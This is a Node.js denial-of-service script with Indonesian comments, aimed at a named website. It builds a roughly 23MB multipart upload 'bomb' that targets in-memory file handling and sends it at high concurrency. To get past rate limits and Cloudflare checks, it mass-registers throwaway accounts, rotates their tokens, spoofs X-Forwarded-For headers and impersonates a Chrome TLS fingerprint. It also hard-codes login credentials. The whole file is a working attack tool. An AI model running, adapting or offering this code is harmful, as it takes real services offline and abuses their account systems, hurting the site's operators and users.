#!/usr/bin/env node
// RAM bomb: POST /api/me/contributions 2x10MB files + 3MB pad (~23MB multer memoryStorage/request)
// Account pool: register 10 akun/15menit per IP (auth limiter), tiap token TTL 15menit + kuota 10 upload/jam.
// Rotasi token; 401/429 -> cooldown. Spawns curl (Chrome JA3 via curl-impersonate) biar CF nggak 1010.
// usage: node fill.mjs [-c conc] [-z dur]
import { spawn, execSync } from 'node:child_process';
import fs from 'node:fs';
import crypto from 'node:crypto';

const args = process.argv.slice(2);
let conc = 100;
let dur = 21000;
for (let i = 0; i < args.length; i++) {
  if (args[i] === '-c') conc = parseInt(args[++i], 10);
  else if (args[i] === '-z') dur = parseInt(args[++i], 10);
}

const WRAP = process.env.WRAP || 'curl';
const HOST = 'sampaimana.hallojanu.me';
const BOMB = '/tmp/bomb.bin';
const CASE = '88620f78-583e-4c69-b4ad-b7c423da0b27';
const MAIN_EMAIL = 'hafidzserang3@bx.id';
const MAIN_PASS = 'SerangDong2026!!';

// pool: { token, until (ms), quota }
const pool = [];
let seq = 0;

function sh(cmd) {
  try {
    return execSync(cmd, { encoding: 'utf8', timeout: 25000, maxBuffer: 4 * 1024 * 1024 });
  } catch {
    return '';
  }
}

function register() {
  seq++;
  const email = `bpool${seq}-${crypto.randomBytes(4).toString('hex')}@bx.id`;
  const out = sh(
    `${WRAP} -s --max-time 20 -X POST https://${HOST}/api/auth/register ` +
    `-H 'Content-Type: application/json' ` +
    `-d '{"email":"${email}","password":"SerangDong2026!!","name":"Pool ${seq}"}'`
  );
  try {
    const j = JSON.parse(out);
    if (j.success && j.data && j.data.accessToken) {
      pool.push({ token: j.data.accessToken, until: Date.now() + 14 * 60 * 1000, quota: 10 });
      return true;
    }
  } catch {}
  return false;
}

function loginMain() {
  const out = sh(
    `${WRAP} -s --max-time 20 -X POST https://${HOST}/api/auth/login ` +
    `-H 'Content-Type: application/json' ` +
    `-d '{"email":"${MAIN_EMAIL}","password":"${MAIN_PASS}"}'`
  );
  try {
    const j = JSON.parse(out);
    if (j.success && j.data && j.data.accessToken) {
      pool.push({ token: j.data.accessToken, until: Date.now() + 14 * 60 * 1000, quota: 10 });
    }
  } catch {}
}

function buildBomb() {
  const bd = '----bx' + crypto.randomBytes(8).toString('hex');
  const parts = [];
  parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="caseId"\r\n\r\n${CASE}\r\n`));
  parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="description"\r\n\r\n${'x'.repeat(40)}\r\n`));
  for (let i = 0; i < 2; i++) {
    const f = Buffer.alloc(10 * 1024 * 1024);
    f.write('\xff\xd8\xff\xe0', 0, 'binary');
    crypto.randomFillSync(f, 4, f.length - 4);
    parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="proofFiles"; filename="p${i}.jpg"\r\nContent-Type: image/jpeg\r\n\r\n`));
    parts.push(f);
    parts.push(Buffer.from('\r\n'));
  }
  const pad = Buffer.alloc(3 * 1024 * 1024, 0x78);
  parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="extra"\r\n\r\n`));
  parts.push(pad);
  parts.push(Buffer.from('\r\n'));
  parts.push(Buffer.from(`--${bd}--\r\n`));
  fs.writeFileSync(BOMB, Buffer.concat(parts));
  return bd;
}

let ok = 0, err = 0, cool = 0;
const deadline = Date.now() + dur * 1000;

function pickToken() {
  const now = Date.now();
  const usable = pool.filter((p) => p.until > now && p.quota > 0);
  if (!usable.length) return null;
  return usable[(Math.random() * usable.length) | 0];
}

function upload(bd) {
  return new Promise((resolve) => {
    const t = pickToken();
    if (!t) { resolve(); return; }
    t.quota--;
    const xff = `${1 + (Math.random() * 223 | 0)}.${Math.random() * 256 | 0}.${Math.random() * 256 | 0}.${1 + (Math.random() * 254 | 0)}`;
    const p = spawn(WRAP, [
      '-s', '-o', '/dev/null', '--max-time', '120',
      '-X', 'POST', `https://${HOST}/api/me/contributions`,
      '-H', `Authorization: Bearer ${t.token}`,
      '-H', `Content-Type: multipart/form-data; boundary=${bd}`,
      '-H', `X-Forwarded-For: ${xff}`,
      '-H', 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
      '--data-binary', `@${BOMB}`,
    ]);
    let code = '';
    p.stdout.on('data', (c) => (code += c));
    p.on('close', (exitCode) => {
      if (exitCode === 0) {
        ok++;
        if (code.includes('"401"') || code.includes('Unauthorized')) {
          t.until = Date.now() + 60 * 1000; // token mati, cool 1menit
          cool++;
        }
      } else {
        err++;
      }
      resolve();
    });
    p.on('error', () => { err++; resolve(); });
  });
}

console.log(`fill conc=${conc} dur=${dur}s wrap=${WRAP} pool-mode`);
const bd = buildBomb();
console.log(`bomb=${fs.statSync(BOMB).size}B boundary=${bd}`);

// boot: login main + register sampai auth limiter nolak (~10/15menit per IP)
loginMain();
let regTries = 0;
while (regTries < 12) {
  if (!register()) break;
  regTries++;
}
console.log(`pool boot: ${pool.length} tokens`);

// tiap 15menit: refresh pool (token lama mati sendiri via `until`)
setInterval(() => {
  const now = Date.now();
  for (let i = pool.length - 1; i >= 0; i--) if (pool[i].until < now) pool.splice(i, 1);
  let n = 0;
  while (n < 10) {
    if (!register()) break;
    n++;
  }
  console.log(`pool refresh: +${n} total=${pool.length}`);
}, 15 * 60 * 1000).unref();

let inflight = 0;
function pump() {
  while (inflight < conc && Date.now() < deadline) {
    if (!pickToken()) break; // nggak ada token usable, tunggu refresh
    inflight++;
    upload(bd).then(() => { inflight--; });
  }
}
pump();
let last = Date.now();
const t = setInterval(() => {
  pump();
  const now = Date.now();
  if (now - last > 30000) {
    console.log(`progress ok=${ok} err=${err} cool=${cool} inflight=${inflight} pool=${pool.length} remaining=${Math.round((deadline - now) / 1000)}s`);
    last = now;
  }
  if (now >= deadline && inflight === 0) {
    clearInterval(t);
    console.log(`done ok=${ok} err=${err}`);
    process.exit(0);
  }
}, 2000);